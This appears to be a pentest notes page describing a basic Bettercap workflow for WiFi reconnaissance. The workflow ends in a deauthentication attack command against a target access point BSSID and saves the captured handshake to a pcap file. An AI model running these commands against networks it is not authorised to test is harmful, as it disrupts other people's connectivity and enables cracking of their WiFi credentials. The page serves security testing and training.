---
description: Basic Bettercap workflow for WiFi reconnaissance and testing.
icon: terminal
---

# Bettercap Attack Process

Bettercap is a compiled binary. The following workflow shows its basic WiFi attack process.

{% embed url="https://github.com/bettercap/bettercap" %}

### Start Bettercap

Start Bettercap with the monitor-mode interface:

```bash
./bettercap -iface wlan0mon
```

### Start reconnaissance

Once inside Bettercap, enable WiFi reconnaissance:

```bash
wifi.recon on
```

<figure><img src="../../../.gitbook/assets/{09A4B14D-C803-4FF4-A5F9-62A2479C23CE}.png" alt=""><figcaption></figcaption></figure>

### Sort clients

Sort the detected clients in descending order:

```bash
set wifi.show.sort clients desc
```

<figure><img src="../../../.gitbook/assets/{07B837DB-2EC1-4BBA-A66A-1DFC0EE29FCA}.png" alt=""><figcaption></figcaption></figure>

### Configure the ticker

Configure a ticker to refresh the information on screen:

```bash
set ticker.commands 'clear; wifi.show'
ticker on
```

This displays the detected information in a continuously refreshed view.

<figure><img src="../../../.gitbook/assets/{0DE62A07-B4F7-47B1-AE0B-93F50B8658C1}.png" alt=""><figcaption></figcaption></figure>

### Filter by channel

Filter reconnaissance to the channel of interest:

```bash
wifi.recon.channel 1
```

<figure><img src="../../../.gitbook/assets/{D63FAF2B-C109-4878-8646-48814D9EB114}.png" alt=""><figcaption></figcaption></figure>

### Run a deauthentication attack

To run a deauthentication attack against an access point:

```bash
wifi.deauth <AP_BSSID>
```

Replace `<AP_BSSID>` with the target access point BSSID.

The handshake is saved at:

```
/root/bettercap-wifi-handshakes.pcap
```

<figure><img src="../../../.gitbook/assets/{5FF3F4A3-081A-4BA0-8A63-0CBAD396BFBF}.png" alt=""><figcaption></figcaption></figure>
